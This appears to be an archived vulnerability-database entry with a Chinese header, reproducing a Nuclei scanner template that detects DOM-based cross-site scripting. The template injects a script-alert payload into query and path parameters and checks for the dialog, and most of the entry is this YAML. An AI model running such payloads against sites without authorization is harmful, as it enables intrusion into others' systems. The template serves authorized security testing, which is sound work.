---
title: 'dom-xss: DOM Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: dom-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/dom-xss.yaml
biupoc_url: https://poc.biu.life/ti/YIXRPsvGE5Yqbbyj9ujmZ9HXEMy04RucHQKAekmwn2SzwIHdfDNxS2T2hAFHQ8nHKAzv-m227KNL
references:
- https://portswigger.net/web-security/cross-site-scripting/dom-based
- https://owasp.org/www-community/attacks/DOM_Based_XSS
- https://www.invicti.com/learn/dom-based-cross-site-scripting-dom-xss
- https://medium.com/@bijay.kumar1857/dom-based-cross-site-scripting-dom-xss-detailed-explanation-5d72dfa872d0
- https://www.feroot.com/education-center/what-is-dom-based-xss/
- https://learn.snyk.io/lesson/dom-based-xss/
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-dom-based/
- https://owasp.org/www-community/Types_of_Cross-Site_Scripting
- https://capec.mitre.org/data/definitions/588.html
- https://www.tenable.com/plugins/was/98109
---

# dom-xss: DOM Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YIXRPsvGE5Yqbbyj9ujmZ9HXEMy04RucHQKAekmwn2SzwIHdfDNxS2T2hAFHQ8nHKAzv-m227KNL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：dom-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects DOM-based Cross Site Scripting (XSS) vulnerabilities.

## PoC

```yaml
id: dom-xss

info:
  name: DOM Cross Site Scripting
  author: theamanrawat,AmirHossein Raeisi,dwisiswant0
  severity: medium
  description: |
    Detects DOM-based Cross Site Scripting (XSS) vulnerabilities.
  impact: |
    Allows attackers to execute malicious scripts in the victim's browser.
  remediation: |
    Sanitize and validate user input to prevent script injection.
  tags: xss,dom,dast,headless,vuln

variables:
  num: "{{rand_int(10000, 99999)}}"

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: reflected

    payloads:
      reflection:
        - "'\"><script>alert({{num}})</script>"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{url_encode(reflection)}}"

      - part: path
        type: postfix
        mode: single
        fuzz:
          - "{{reflection}}"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - reflected == true
          - reflected_message == num
        condition: and
# digest: 4a0a00473045022100ab7d3e31b10ba461a1b5c8d1d880d83ed088b9d9e1f748c2f9e5a02a9873bc9d02205c4add73ab166492aa535bae434b5fe7c03e51edc0c87e158e03be50a4ad0e82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dom-xss-dom-cross-site-scripting.yaml`](../../pocs/2025/2025_dom-xss-dom-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/dom-xss.yaml
- https://portswigger.net/web-security/cross-site-scripting/dom-based
- https://owasp.org/www-community/attacks/DOM_Based_XSS
- https://www.invicti.com/learn/dom-based-cross-site-scripting-dom-xss
- https://medium.com/@bijay.kumar1857/dom-based-cross-site-scripting-dom-xss-detailed-explanation-5d72dfa872d0
- https://www.feroot.com/education-center/what-is-dom-based-xss/
- https://learn.snyk.io/lesson/dom-based-xss/
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-dom-based/
- https://owasp.org/www-community/Types_of_Cross-Site_Scripting
- https://capec.mitre.org/data/definitions/588.html
- https://www.tenable.com/plugins/was/98109
